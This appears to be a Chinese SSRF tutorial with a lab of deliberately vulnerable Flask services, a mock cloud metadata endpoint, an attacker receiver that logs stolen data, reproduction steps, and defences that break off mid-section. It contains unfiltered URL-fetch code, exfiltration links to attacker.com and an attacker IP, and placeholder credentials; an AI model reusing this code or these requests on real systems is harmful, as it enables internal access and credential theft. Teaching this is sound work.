# **· 什么是服务端请求伪造（SSRF）**

> SSRF 是一种安全漏洞，攻击者能够诱使**服务器端应用程序**向攻击者指定的任意域名、IP地址、内部系统或服务发起非预期的 HTTP 请求。

**关键点**：

- **目标**：存在漏洞的**服务器应用程序**本身。
- **手段**：操纵服务器去发起请求。
- **结果**：服务器成为了攻击者的“代理”或“跳板”，可以访问其网络环境内的其他资源，而这些资源通常对外部网络是不可见的。

**简单比喻**：
想象一个酒店的前台（服务器）可以应客人要求，派服务生去酒店内部任何地方（内部网络）取东西。一个恶意客人（攻击者）没有权限进入后厨或管理层办公室。但他欺骗前台说：“请让服务生去 `http://厨房/秘制酱料配方` 拿给我。” 如果前台不加验证，就会派服务生去取，并把配方交给客人。这个“欺骗前台派服务生去内部拿东西”的过程，就是 SSRF。

---

# **· SSRF 是如何发生的**

`漏洞产生的根本原因是`：**应用程序在获取用户提供的URL或地址参数时，没有进行充分的验证、过滤或限制，就直接使用该地址发起网络请求。**

> #### 常见的触发 SSRF 的功能点：

1. **数据获取/导入**：从用户提供的 URL 获取图片、文档、RSS 源等。
2. **网页爬虫/链接预览**：生成链接预览时，服务器会去获取目标网页内容。
3. **文件处理**：从 URL 读取文件进行处理（如 PDF 生成、图像转换）。
4. **API 调用**：将用户输入作为参数拼接到内部 API 的请求地址中。
5. **代理服务**：显式的代理功能（如 `?proxy=http://xxx`）。

![1768650916549](images/1768650916549.png)

---

#  **· SSRF 的攻击场景与危害**

> SSRF 的危害远超简单的“服务器发个请求”，其真正威力在于**访问受保护的内部资源**。

## 攻击服务器本机：

- 访问 `http://127.0.0.1:80` 或 `http://localhost:8080/admin`，攻击服务器自身的 Web 管理界面或服务。
- 访问 `http://0.0.0.0:8080`。

## 攻击内部网络：

- 对内网 IP 段（如 `192.168.x.x`， `10.x.x.x`， `172.16.x.x`）进行端口扫描，发现内部服务（数据库、Redis、ES、管理后台等）。
- 直接与这些内部服务交互，例如向未授权 Redis 发送 `FLUSHALL` 命令，或从数据库读取数据。

## 窃取云服务元数据：

- **这是云环境下最经典的 SSRF 攻击！**
- 云平台（AWS, Azure, GCP, Aliyun 等）通常会在虚拟机实例内部提供一个特殊的、只能从实例内部访问的元数据服务地址（如 AWS 的 `http://169.254.169.254`）。
- 该服务包含**极其敏感的信息**：访问密钥、安全凭证、角色信息、用户数据等。
- 一旦攻击者通过 SSRF 访问到这个端点，就可能完全接管该云实例甚至整个云账户。

## 绕过访问控制：

- 如果服务器认为来自 `127.0.0.1` 的请求是“可信的”，攻击者就可以通过 SSRF 伪造成本地请求，绕过身份验证（`localhost` 作为一个信任来源）。

## 反射型 SSRF 与内部服务利用：

- 诱使服务器向内部服务发起请求，并根据响应内容（如错误信息、响应时间）进行“盲打”（Blind SSRF），或利用内部服务的已知漏洞（如 SQL 注入、命令执行）进行进一步攻击。

---

#  **· SSRF 的类型**

**基本型 SSRF**：服务器会将目标资源的完整响应返回给攻击者。攻击者可以直接看到响应内容。

**盲打型 SSRF**：服务器发起了请求，但响应不会返回给攻击者。攻击者需要通过**外带技术（Out-of-Band， OOB）** 或观察应用的**侧信道**（如响应时间、错误信息）来判断请求是否被执行。

- OOB 示例：让服务器向攻击者控制的 DNS 服务器发起请求（`http://your-unique-id.attacker.com`），通过 DNS 查询日志来确认漏洞存在。

---

# **· 漏洞复现**

`Ubuntu20.4 + Python3.11 + kali2024 + Windows11`

`以下环境用于网络安全学习，切勿部署于生产环境`

## ( 一 ) 环境搭建

### 1. 准备环境

> 首先，确保已安装必要的工具：

```bash
# 更新系统
sudo apt update
sudo apt install -y python3 python3-pip git

# 安装必要的Python库
pip3 install flask requests redis beautifulsoup4

# 如果测试Redis，安装Redis
sudo apt install -y redis-server
```

### 2. 漏洞应用（SSRF Vulnerable App）

创建文件 `vulnerable_app.py`：

```python
from flask import Flask, request, render_template_string, jsonify
import requests
import socket
import urllib.parse
import os

app = Flask(__name__)

# 首页 - 展示各种SSRF功能
@app.route('/')
def index():
    return '''
    <h1>SSRF漏洞实验环境</h1>
    <h2>功能列表：</h2>
    <ol>
        <li><a href="/fetch?url=http://example.com">1. 基本URL获取功能</a></li>
        <li><a href="/admin">2. 管理面板（仅限本地访问）</a></li>
        <li><a href="/proxy">3. 代理功能</a></li>
        <li><a href="/webhook">4. Webhook测试功能</a></li>
        <li><a href="/image">5. 图片处理功能</a></li>
        <li><a href="/scan">6. 端口扫描功能（内部）</a></li>
    </ol>
    <h3>攻击演示链接：</h3>
    <ul>
        <li><a href="/fetch?url=http://127.0.0.1:8081/admin/secret">攻击本机管理面板</a></li>
        <li><a href="/fetch?url=http://localhost:8082/api/users">攻击内部API</a></li>
        <li><a href="/fetch?url=http://169.254.169.254/latest/meta-data/">攻击云元数据</a></li>
        <li><a href="/fetch?url=http://127.0.0.1:6379/info">攻击Redis服务</a></li>
        <li><a href="/webhook?url=http://attacker.com:9000/steal">SSRF盲打</a></li>
    </ul>
    '''

# 1. 基本URL获取功能 - 存在SSRF漏洞
@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    if not url:
        return '请提供URL参数，例如: /fetch?url=http://example.com'
    
    try:
        # 直接请求用户提供的URL - 存在SSRF漏洞
        response = requests.get(url, timeout=5)
        return f'''
        <h3>获取URL: {url}</h3>
        <h4>状态码: {response.status_code}</h4>
        <h4>响应头:</h4>
        <pre>{dict(response.headers)}</pre>
        <h4>响应内容:</h4>
        <textarea rows="20" cols="100">{response.text[:5000]}</textarea>
        '''
    except Exception as e:
        return f'请求失败: {str(e)}'

# 2. 仅限本地访问的管理面板
@app.route('/admin')
def admin_panel():
    # 检查是否来自本地
    client_ip = request.remote_addr
    if client_ip in ['127.0.0.1', 'localhost', '::1']:
        return '''
        <h1>管理员面板</h1>
        <p>欢迎，管理员！</p>
        <h3>敏感信息：</h3>
        <ul>
            <li>数据库密码: root@123456</li>
            <li>API密钥: sk_live_51H7z8LkK4e9r9v8d</li>
            <li>SSH密钥: -----BEGIN RSA PRIVATE KEY-----</li>
        </ul>
        <a href="/admin/secret">查看更多秘密</a>
        '''
    else:
        return f'''
        <h1>访问被拒绝</h1>
        <p>IP地址 {client_ip} 无权访问此页面。</p>
        <p>此页面仅允许本地访问。</p>
        '''

@app.route('/admin/secret')
def admin_secret():
    client_ip = request.remote_addr
    if client_ip in ['127.0.0.1', 'localhost', '::1']:
        return '''
        <h1>顶级秘密</h1>
        <p>项目代号: 彩虹猫</p>
        <p>启动密码: 核弹发射密码: 00000000</p>
        <p>内网数据库: 192.168.1.100:3306</p>
        '''
    else:
        return '禁止访问'

# 3. 代理功能 - 另一个SSRF漏洞
@app.route('/proxy')
def proxy():
    return '''
    <h2>代理功能</h2>
    <form action="/proxy/fetch" method="GET">
        <input type="text" name="url" placeholder="输入URL" size="80">
        <input type="submit" value="获取">
    </form>
    <p>示例: http://example.com</p>
    '''

@app.route('/proxy/fetch')
def proxy_fetch():
    url = request.args.get('url')
    if not url:
        return redirect('/proxy')
    
    # 存在SSRF漏洞 - 无过滤
    try:
        response = requests.get(url, timeout=5)
        return response.text[:10000]
    except Exception as e:
        return f'错误: {str(e)}'

# 4. Webhook测试功能 - 盲打SSRF
@app.route('/webhook')
def webhook():
    url = request.args.get('url')
    if not url:
        return '''
        <h2>Webhook测试</h2>
        <form>
            <input type="text" name="url" placeholder="Webhook URL" size="80">
            <input type="submit" value="测试">
        </form>
        <p>服务器会向您提供的URL发送一个POST请求</p>
        '''
    
    # 盲SSRF - 服务器发送请求但不返回响应给用户
    try:
        data = {
            'event': 'webhook_test',
            'server': 'vulnerable_app',
            'secret': '内部密钥: S3cr3tK3y2024!',
            'timestamp': '2024-01-15T10:30:00Z'
        }
        # 发送请求但不在页面上显示响应
        response = requests.post(url, json=data, timeout=3)
        return f'Webhook已发送到 {url} (状态码: {response.status_code})'
    except Exception as e:
        return f'Webhook发送失败: {str(e)}'

# 5. 图片处理功能 - 通过文件协议SSRF
@app.route('/image')
def image_processor():
    url = request.args.get('url')
    if not url:
        return '''
        <h2>图片处理</h2>
        <form>
            <input type="text" name="url" placeholder="图片URL" size="80">
            <input type="submit" value="处理">
        </form>
        '''
    
    # 模拟图片处理
    try:
        response = requests.get(url, timeout=5)
        return f'''
        <h3>图片处理结果</h3>
        <p>URL: {url}</p>
        <p>文件大小: {len(response.content)} 字节</p>
        <p>内容类型: {response.headers.get("content-type", "未知")}</p>
        <p>前100字节: {response.content[:100]}</p>
        '''
    except Exception as e:
        return f'处理失败: {str(e)}'

# 6. 内部端口扫描功能
@app.route('/scan')
def port_scanner():
    host = request.args.get('host', '127.0.0.1')
    ports = request.args.get('ports', '80,443,8080,8081,8082,6379')
    
    if not host:
        return '''
        <h2>内部端口扫描</h2>
        <form>
            主机: <input type="text" name="host" value="127.0.0.1"><br>
            端口: <input type="text" name="ports" value="80,443,8080,8081,8082,6379"><br>
            <input type="submit" value="扫描">
        </form>
        '''
    
    results = []
    port_list = [int(p.strip()) for p in ports.split(',')]
    
    for port in port_list:
        try:
            # 创建socket连接测试端口
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((host, port))
            sock.close()
            
            if result == 0:
                results.append(f'端口 {port}: 开放')
                
                # 如果是HTTP服务，尝试获取响应
                if port in [80, 443, 8080, 8081, 8082, 8083]:
                    try:
                        scheme = 'https' if port == 443 else 'http'
                        response = requests.get(f'{scheme}://{host}:{port}', timeout=2)
                        results.append(f'  HTTP {response.status_code}: {response.text[:100]}...')
                    except:
                        pass
            else:
                results.append(f'端口 {port}: 关闭')
        except Exception as e:
            results.append(f'端口 {port}: 错误 - {str(e)}')
    
    return '<br>'.join(results)

# 启动服务器
if __name__ == '__main__':
    print("启动SSRF漏洞应用...")
    print("访问地址: http://127.0.0.1:8080")
    print("攻击示例: http://127.0.0.1:8080/fetch?url=http://127.0.0.1:8081/admin")
    app.run(host='0.0.0.0', port=8080, debug=True)
```

### 3. 内部管理面板（仅本地访问）

创建文件 `internal_admin.py`：

```python
from flask import Flask, request, redirect

app = Flask(__name__)

@app.route('/')
def index():
    client_ip = request.remote_addr
    return f'''
    <h1>内部管理面板</h1>
    <p>客户端IP: {client_ip}</p>
    <p>测试路径: <a href="/admin">/admin</a> | <a href="/admin/secret">/admin/secret</a></p>
    <nav>
        <a href="/admin">管理首页</a> |
        <a href="/admin/users">用户管理</a> |
        <a href="/admin/config">系统配置</a> |
        <a href="/admin/backup">数据备份</a>
    </nav>
    '''

@app.route('/admin')
@app.route('/admin/')
def admin():
    client_ip = request.remote_addr
    if client_ip not in ['127.0.0.1', 'localhost', '::1']:
        return f'''
        <h1>403 禁止访问</h1>
        <p>IP {client_ip} 无权访问内部管理面板</p>
        <p>此页面仅允许本地访问 (127.0.0.1/localhost)</p>
        <p>当前路径: /admin</p>
        ''', 403
    
    return '''
    <h1>系统管理面板</h1>
    <h2>服务器状态:</h2>
    <ul>
        <li>CPU使用率: 24%</li>
        <li>内存使用率: 67%</li>
        <li>磁盘空间: 345GB/500GB</li>
    </ul>
    <h2>最近日志:</h2>
    <pre>2024-01-15 10:00:00 用户admin登录成功
2024-01-15 09:45:00 数据库备份完成
2024-01-15 09:30:00 检测到异常登录尝试</pre>
    <h3>秘密链接:</h3>
    <ul>
        <li><a href="/admin/secret">查看顶级秘密</a></li>
    </ul>
    '''

@app.route('/admin/secret')
def admin_secret():
    client_ip = request.remote_addr
    print(f"访问/admin/secret的IP: {client_ip}")  # 调试信息
    
    # 允许本地地址访问
    if client_ip in ['127.0.0.1', '::1'] or client_ip == 'localhost':
        return '''
        <h1>🏆 顶级秘密 🏆</h1>
        <div style="background-color: #f0f0f0; padding: 20px; border: 2px solid red;">
            <h3>🔐 核心机密信息：</h3>
            <ul>
                <li><strong>项目代号</strong>: 彩虹猫行动 (Operation Rainbow Cat)</li>
                <li><strong>核弹发射密码</strong>: 00000000</li>
                <li><strong>内网数据库</strong>: 192.168.1.100:3306</li>
                <li><strong>数据库凭证</strong>: root/Admin@123456!</li>
                <li><strong>SSH私钥</strong>: -----BEGIN RSA PRIVATE KEY-----<br>MIIEpQIBAAKCAQEA7...<br>-----END RSA PRIVATE KEY-----</li>
                <li><strong>API主密钥</strong>: sk_live_51H7z8LkK4e9r9v8d2s3a4f5g6h7j8k9</li>
                <li><strong>财务系统密码</strong>: Finance@2024!</li>
            </ul>
        </div>
        <p style="color: green; font-weight: bold;">✅ 成功绕过访问控制！通过SSRF访问到了仅限本地的秘密页面。</p>
        <hr>
        <a href="/admin">返回管理首页</a>
        '''
    else:
        return f'''
        <h1>🚫 访问被拒绝</h1>
        <div style="background-color: #ffe6e6; padding: 15px; border: 1px solid red;">
            <p><strong>禁止访问内部秘密页面！</strong></p>
            <p>你的IP地址: <code>{client_ip}</code></p>
            <p>此页面仅允许来自本地 (127.0.0.1/localhost) 的访问。</p>
            <p>当前路径: /admin/secret</p>
        </div>
        <p>这是SSRF漏洞的典型场景：通过服务器作为代理，绕过IP限制访问内部资源。</p>
        ''', 403

@app.route('/admin/users')
def admin_users():
    client_ip = request.remote_addr
    if client_ip not in ['127.0.0.1', '::1']:
        return f'<h1>403 禁止访问</h1><p>IP {client_ip} 无权访问此页面</p>', 403
    
    return '''
    <h1>用户管理</h1>
    <table border="1" style="border-collapse: collapse;">
        <tr style="background-color: #4CAF50; color: white;">
            <th>ID</th><th>用户名</th><th>邮箱</th><th>角色</th><th>最后登录</th>
        </tr>
        <tr><td>1</td><td>admin</td><td>admin@company.com</td><td>超级管理员</td><td>2024-01-15 09:58:00</td></tr>
        <tr><td>2</td><td>john</td><td>john@company.com</td><td>管理员</td><td>2024-01-14 16:30:00</td></tr>
        <tr><td>3</td><td>jane</td><td>jane@company.com</td><td>审计员</td><td>2024-01-15 08:15:00</td></tr>
        <tr><td>4</td><td>alice</td><td>alice@company.com</td><td>开发人员</td><td>2024-01-15 10:15:00</td></tr>
    </table>
    <p>共 4 个用户</p>
    '''

@app.route('/admin/config')
def admin_config():
    client_ip = request.remote_addr
    if client_ip not in ['127.0.0.1', '::1']:
        return f'<h1>403 禁止访问</h1><p>IP {client_ip} 无权访问此页面</p>', 403
    
    return '''
    <h1>系统配置</h1>
    
    <h3>🔧 数据库配置:</h3>
    <div style="background-color: #e8f4f8; padding: 10px; border-left: 4px solid #2196F3;">
    <pre>DB_HOST = "192.168.1.100"
DB_PORT = 3306
DB_USER = "root"
DB_PASSWORD = "R00tP@ssw0rd!2024"
DB_NAME = "production_db"
DB_CHARSET = "utf8mb4"
MAX_CONNECTIONS = 100</pre>
    </div>
    
    <h3>🔑 API密钥:</h3>
    <div style="background-color: #fff3cd; padding: 10px; border-left: 4px solid #ffc107;">
    <pre>AWS_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE"
AWS_SECRET_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
STRIPE_SECRET_KEY = "sk_live_51H7z8LkK4e9r9v8d2s3a4f5g6h7j8k9"
GITHUB_TOKEN = "ghp_16C7e42F292c6912E7710c838347Ae178B4a"
SLACK_WEBHOOK = "https://hooks.slack.com/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX"</pre>
    </div>
    
    <h3>🌐 外部服务:</h3>
    <div style="background-color: #d4edda; padding: 10px; border-left: 4px solid #28a745;">
    <pre>S3_BUCKET = "company-backup-prod"
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587
SMTP_USER = "alerts@company.com"
SMTP_PASSWORD = "Email@Alert2024!"</pre>
    </div>
    '''

@app.route('/admin/backup')
def admin_backup():
    client_ip = request.remote_addr
    if client_ip not in ['127.0.0.1', '::1']:
        return f'<h1>403 禁止访问</h1><p>IP {client_ip} 无权访问此页面</p>', 403
    
    return '''
    <h1>📂 数据备份</h1>
    
    <h3>备份文件列表:</h3>
    <ul>
        <li><a href="/backup/db_20240115.sql.gz">db_20240115.sql.gz</a> (2.4GB) - <span style="color: green;">今天</span></li>
        <li><a href="/backup/db_20240114.sql.gz">db_20240114.sql.gz</a> (2.3GB) - 昨天</li>
        <li><a href="/backup/logs_20240115.tar">logs_20240115.tar</a> (1.1GB) - 系统日志</li>
        <li><a href="/backup/config_20240115.tar.gz">config_20240115.tar.gz</a> (45MB) - 配置文件</li>
    </ul>
    
    <h3>🛠️ 备份命令:</h3>
    <div style="background-color: #f8f9fa; padding: 10px; font-family: monospace;">
    <code>mysqldump -u root -pR00tP@ssw0rd!2024 --all-databases --routines --events | gzip > /backup/db_$(date +%Y%m%d).sql.gz</code>
    </div>
    
    <h3>🕒 备份计划:</h3>
    <pre>0 2 * * * /usr/local/bin/backup.sh        # 每天凌晨2点全量备份
0 */6 * * * /usr/local/bin/incremental.sh  # 每6小时增量备份</pre>
    '''

@app.route('/backup/<filename>')
def download_backup(filename):
    client_ip = request.remote_addr
    if client_ip not in ['127.0.0.1', '::1']:
        return f'''
        <h1>403 禁止访问</h1>
        <p>IP {client_ip} 无权下载备份文件</p>
        <p>尝试下载: {filename}</p>
        ''', 403
    
    return f'''
    <h1>📥 下载文件: {filename}</h1>
    <div style="background-color: #e7f3ff; padding: 20px;">
        <p><strong>文件大小:</strong> 2.4GB</p>
        <p><strong>MD5校验和:</strong> a1b2c3d4e5f678901234567890123456</p>
        <p><strong>创建时间:</strong> 2024-01-15 02:00:00</p>
        <p><strong>状态:</strong> <span style="color: green;">✓ 完整性验证通过</span></p>
    </div>
    <p>开始下载...</p>
    <p style="font-style: italic;">(这是一个模拟的下载页面，实际环境中会触发文件下载)</p>
    '''

if __name__ == '__main__':
    print("=" * 60)
    print("启动内部管理面板...")
    print("监听地址: http://127.0.0.1:8081")
    print("")
    print("测试链接:")
    print("1. 首页: http://127.0.0.1:8081/")
    print("2. 管理面板: http://127.0.0.1:8081/admin")
    print("3. 秘密页面: http://127.0.0.1:8081/admin/secret")
    print("=" * 60)
    app.run(host='127.0.0.1', port=8081, debug=True)
```

### 4. 内部API服务

创建文件 `internal_api.py`：

```python
from flask import Flask, jsonify, request

app = Flask(__name__)

# 模拟用户数据
users = [
    {"id": 1, "username": "admin", "email": "admin@company.com", "role": "admin", "password": "Admin@123"},
    {"id": 2, "username": "john", "email": "john@company.com", "role": "user", "password": "John@2024"},
    {"id": 3, "username": "jane", "email": "jane@company.com", "role": "user", "password": "Jane@2024"}
]

# 模拟订单数据
orders = [
    {"id": 1001, "user_id": 2, "product": "iPhone 15 Pro", "price": 999.99, "status": "shipped"},
    {"id": 1002, "user_id": 3, "product": "MacBook Pro", "price": 2499.99, "status": "processing"},
    {"id": 1003, "user_id": 1, "product": "AirPods Pro", "price": 249.99, "status": "delivered"}
]

@app.route('/')
def index():
    return '''
    <h1>内部API服务</h1>
    <p>可用端点:</p>
    <ul>
        <li><a href="/api/users">GET /api/users</a> - 获取用户列表</li>
        <li><a href="/api/orders">GET /api/orders</a> - 获取订单列表</li>
        <li><a href="/api/health">GET /api/health</a> - 健康检查</li>
        <li><a href="/api/config">GET /api/config</a> - 配置文件</li>
    </ul>
    '''

@app.route('/api/users')
def get_users():
    # 简单的API端点，无认证
    return jsonify(users)

@app.route('/api/orders')
def get_orders():
    return jsonify(orders)

@app.route('/api/health')
def health_check():
    return jsonify({
        "status": "healthy",
        "service": "internal-api",
        "version": "1.0.0",
        "uptime": "15 days"
    })

@app.route('/api/config')
def get_config():
    # 模拟配置文件
    return jsonify({
        "database": {
            "host": "192.168.1.100",
            "port": 3306,
            "name": "production_db",
            "user": "api_user",
            "password": "ApiP@ssw0rd123!"
        },
        "redis": {
            "host": "192.168.1.101",
            "port": 6379,
            "password": "RedisP@ss2024"
        },
        "s3": {
            "bucket": "company-backup",
            "access_key": "AKIAEXAMPLEKEY123",
            "secret_key": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
        }
    })

@app.route('/api/user/<int:user_id>')
def get_user(user_id):
    user = next((u for u in users if u["id"] == user_id), None)
    if user:
        return jsonify(user)
    return jsonify({"error": "User not found"}), 404

if __name__ == '__main__':
    print("启动内部API服务...")
    print("访问地址: http://127.0.0.1:8082")
    app.run(host='127.0.0.1', port=8082, debug=True)
```

### 5. 云元数据模拟服务

创建文件 `cloud_metadata.py`：

```python
from flask import Flask, jsonify

app = Flask(__name__)

@app.route('/')
def index():
    return '''
    <h1>云元数据服务 (模拟AWS/Aliyun)</h1>
    <p>此服务模拟云平台的元数据服务，通常位于 http://169.254.169.254</p>
    <p>访问端点:</p>
    <ul>
        <li><a href="/latest/meta-data/">/latest/meta-data/</a></li>
        <li><a href="/latest/meta-data/iam/security-credentials/">/latest/meta-data/iam/security-credentials/</a></li>
        <li><a href="/latest/user-data">/latest/user-data</a></li>
    </ul>
    '''

@app.route('/latest/meta-data/')
def metadata_root():
    return '''
    ami-id
    ami-launch-index
    ami-manifest-path
    block-device-mapping/
    events/
    hostname
    iam/
    instance-action
    instance-id
    instance-type
    local-hostname
    local-ipv4
    mac
    metrics/
    network/
    placement/
    profile
    public-hostname
    public-ipv4
    public-keys/
    reservation-id
    security-groups
    services/
    '''

@app.route('/latest/meta-data/iam/security-credentials/')
def iam_roles():
    return 'admin-role'

@app.route('/latest/meta-data/iam/security-credentials/<role>')
def iam_credentials(role):
    if role == 'admin-role':
        return jsonify({
            "Code": "Success",
            "LastUpdated": "2024-01-15T10:00:00Z",
            "Type": "AWS-HMAC",
            "AccessKeyId": "ASIA6GG7PSQG2ZEXAMPLE",
            "SecretAccessKey": "bLxX8JPlG2Lsk9TRbR8jvLpM8u7C5JzEXAMPLEKEY",
            "Token": "AgoJb3JpZ2luX2VjEJj//////////wEaCXVzLWVhc3QtMSJHMEUCIQCYh7cJZm7CgQ3Fk6l6..." ,
            "Expiration": "2024-01-15T16:00:00Z"
        })
    return jsonify({"error": "Role not found"}), 404

@app.route('/latest/user-data')
def user_data():
    return '''
    #!/bin/bash
    echo "Starting initialization..."
    export DB_PASSWORD="CloudDB@Pass123"
    export API_KEY="sk_live_51H7z8LkK4e9r9v8d"
    wget -O /tmp/init.sh http://internal-server/scripts/init.sh
    chmod +x /tmp/init.sh
    /tmp/init.sh
    '''

@app.route('/latest/meta-data/ami-id')
def ami_id():
    return 'ami-0abcdef1234567890'

@app.route('/latest/meta-data/instance-id')
def instance_id():
    return 'i-0a1b2c3d4e5f6g7h8'

@app.route('/latest/meta-data/public-ipv4')
def public_ip():
    return '203.0.113.123'

@app.route('/latest/meta-data/local-ipv4')
def private_ip():
    return '10.0.1.15'

if __name__ == '__main__':
    print("启动云元数据模拟服务...")
    print("访问地址: http://127.0.0.1:8083")
    print("模拟地址: http://169.254.169.254:8083")
    app.run(host='0.0.0.0', port=8083, debug=True)
```

### 6. 攻击者服务器（用于接收盲打SSRF数据）

创建文件 `attacker_server.py`：

```python
from flask import Flask, request, jsonify
import json
import time

app = Flask(__name__)

# 存储接收到的请求
received_requests = []

@app.route('/')
def index():
    return f'''
    <h1>攻击者服务器</h1>
    <p>用于接收SSRF盲打数据</p>
    <p>服务器时间: {time.strftime("%Y-%m-%d %H:%M:%S")}</p>
    <h3>接收到的请求 ({len(received_requests)}):</h3>
    <ol>
        {''.join([f'<li>{req}</li>' for req in received_requests[-10:]])}
    </ol>
    <p><a href="/clear">清除记录</a></p>
    <hr>
    <h3>测试端点:</h3>
    <ul>
        <li><a href="/steal">/steal</a> - 窃取数据端点</li>
        <li><a href="/log">/log</a> - 记录请求</li>
        <li><a href="/dump">/dump</a> - 查看所有数据</li>
        <li><a href="/dns">/dns</a> - DNS回调测试</li>
    </ul>
    '''

@app.route('/steal', methods=['GET', 'POST'])
def steal_data():
    # 记录所有请求信息
    req_data = {
        'timestamp': time.strftime("%Y-%m-%d %H:%M:%S"),
        'method': request.method,
        'headers': dict(request.headers),
        'args': dict(request.args),
        'form': dict(request.form),
        'json': request.json if request.is_json else None,
        'remote_addr': request.remote_addr
    }
    
    received_requests.append(json.dumps(req_data, indent=2))
    
    # 保存到文件
    with open('stolen_data.txt', 'a') as f:
        f.write(f"\n{'='*60}\n")
        f.write(json.dumps(req_data, indent=2))
    
    return jsonify({"status": "success", "message": "Data received"})

@app.route('/log')
def log_request():
    req_data = {
        'timestamp': time.strftime("%Y-%m-%d %H:%M:%S"),
        'path': request.path,
        'method': request.method,
        'ip': request.remote_addr,
        'user_agent': request.headers.get('User-Agent'),
        'params': dict(request.args)
    }
    
    received_requests.append(f"GET /log from {request.remote_addr}")
    
    return f'''
    <h2>请求已记录</h2>
    <pre>{json.dumps(req_data, indent=2)}</pre>
    <p><a href="/">返回首页</a></p>
    '''

@app.route('/dump')
def dump_data():
    return f'''
    <h1>所有窃取的数据</h1>
    <pre>
    {chr(10).join(received_requests)}
    </pre>
    '''

@app.route('/clear')
def clear_data():
    received_requests.clear()
    return '数据已清除<br><a href="/">返回首页</a>'

@app.route('/dns')
def dns_callback():
    # DNS外带测试
    subdomain = request.args.get('id', 'test')
    with open('dns_requests.txt', 'a') as f:
        f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} - DNS callback: {subdomain}\n")
    
    return f'DNS callback received for {subdomain}'

# 用于接收HTTP盲打数据的各种端点
@app.route('/api/leak', methods=['POST'])
def api_leak():
    data = request.get_data()
    with open('http_leaks.txt', 'ab') as f:
        f.write(f"\n[{time.strftime('%Y-%m-%d %H:%M:%S')}] ".encode())
        f.write(data)
        f.write(b"\n")
    
    return 'OK'

@app.route('/ssrf/<path:subpath>')
def catch_all(subpath):
    # 捕获所有其他请求
    info = {
        'time': time.strftime("%Y-%m-%d %H:%M:%S"),
        'path': f'/{subpath}',
        'method': request.method,
        'ip': request.remote_addr,
        'query': dict(request.args),
        'headers': {k: v for k, v in request.headers.items() if k.lower() not in ['host', 'user-agent']}
    }
    
    received_requests.append(f"GET /{subpath} from {request.remote_addr}")
    
    return jsonify(info)

if __name__ == '__main__':
    print("启动攻击者服务器...")
    print("监听地址: http://0.0.0.0:9000")
    app.run(host='0.0.0.0', port=9000, debug=True)
```

### 7. 启动脚本

创建启动脚本 `start_environment.sh`：

```bash
#!/bin/bash

echo "启动SSRF漏洞实验环境..."
echo "========================================"

# 设置环境变量
export FLASK_ENV=development

# 启动Redis服务（如果已安装）
echo "1. 检查Redis服务..."
if ! pgrep redis-server > /dev/null; then
    echo "   启动Redis..."
    redis-server --daemonize yes --port 6379
    sleep 2
fi

# 启动各个服务
echo "2. 启动漏洞应用 (端口 8080)..."
python3 vulnerable_app.py > vulnerable_app.log 2>&1 &
VULN_PID=$!
sleep 2

echo "3. 启动内部管理面板 (端口 8081)..."
python3 internal_admin.py > internal_admin.log 2>&1 &
ADMIN_PID=$!
sleep 2

echo "4. 启动内部API服务 (端口 8082)..."
python3 internal_api.py > internal_api.log 2>&1 &
API_PID=$!
sleep 2

echo "5. 启动云元数据服务 (端口 8083)..."
python3 cloud_metadata.py > cloud_metadata.log 2>&1 &
CLOUD_PID=$!
sleep 2

echo ""
echo "========================================"
echo "所有服务已启动！"
echo ""
echo "访问以下地址:"
echo "1. 漏洞应用:     http://localhost:8080"
echo "2. 内部管理面板: http://localhost:8081 (仅限本地访问)"
echo "3. 内部API服务:  http://localhost:8082"
echo "4. 云元数据服务: http://localhost:8083"
echo ""
echo "日志文件:"
echo "  vulnerable_app.log, internal_admin.log, internal_api.log"
echo "  cloud_metadata.log, attacker_server.log"
echo ""
echo "按 Ctrl+C 停止所有服务"
echo "========================================"

# 等待Ctrl+C
trap "echo '正在停止所有服务...'; kill $VULN_PID $ADMIN_PID $API_PID $CLOUD_PID $ATTACKER_PID; echo '服务已停止'; exit" INT

# 保持脚本运行
while true; do
    sleep 1
done
```

## ( 二 ) 场景复现

![1768748829449](images/1768748829449.png)

![1768748858664](images/1768748858664.png)

### 场景1：攻击服务器本机

```bash
访问: http://10.0.0.222:8080/fetch?url=http://127.0.0.1:8081/admin/secret
绕过限制访问本地管理面板，获取敏感信息
```

![1768748922366](images/1768748922366.png)

![1768748963548](images/1768748963548.png)

![1768749084133](images/1768749084133.png)

### 场景2：攻击内部网络

```bash
访问: http://10.0.0.222:8080/fetch?url=http://localhost:8082/api/config
访问内部API服务，获取数据库凭证和配置信息
```

![1768749115649](images/1768749115649.png)



### 场景3：绕过访问控制（云元数据）

```bash
http://10.0.0.222:8080/fetch?url=http://localhost:8083/latest/meta-data/
模拟访问云元数据服务，获取云平台凭证
```

![1768749243093](images/1768749243093.png)



### 场景4：SSRF盲打

```bash
访问: http://10.0.0.222:8080/webhook?url=http://10.0.0.213:9000/steal
触发服务器向攻击者服务器发送包含敏感数据的POST请求
```

`Webhook是基于 HTTP 的事件驱动回调机制。它允许一个应用在特定事件发生时，自动向另一个应用配置的 URL 发送实时通知和数据，无需接收方主动轮询。`

![1768751747952](images/1768751747952.png)

![1768751477936](images/1768751477936.png)

![1768751604260](images/1768751604260.png)

![1768751631846](images/1768751631846.png)

### 场景5：端口扫描

```bash
访问: http://10.0.0.222:8080/scan?host=127.0.0.1
扫描本地开放端口，发现内部服务
```

![1768751959242](images/1768751959242.png)

```bash
扫描内网端口
```

![1768751996138](images/1768751996138.png)

---

# **· 防御措施**

## 1. 输入验证

- 使用**白名单**验证域名/IP
- 禁止访问私有IP段（`127.0.0.1`、`192.168.x.x`、`10.x.x.x`等）
- 禁用危险协议（`file://`、`gopher://`、`dict://`）

## 2. 请求过滤

- 解析用户提供的URL，获取主机名
- DNS解析后检查IP是否属于内网
- 验证端口是否为允许范围

## 3. 架构隔离

- 将可发起外部请求的服务部署在**隔离网络**
- 实施**网络分段**，限制内部资源访问
- 内部服务也需**身份认证**，不依赖网络位置

## 4. 代码层面

- 使用受信任的HTTP客户端库
- 设置请求超时和重试限制
- 验证响应内容和类型

## 5. 云环境特殊防护

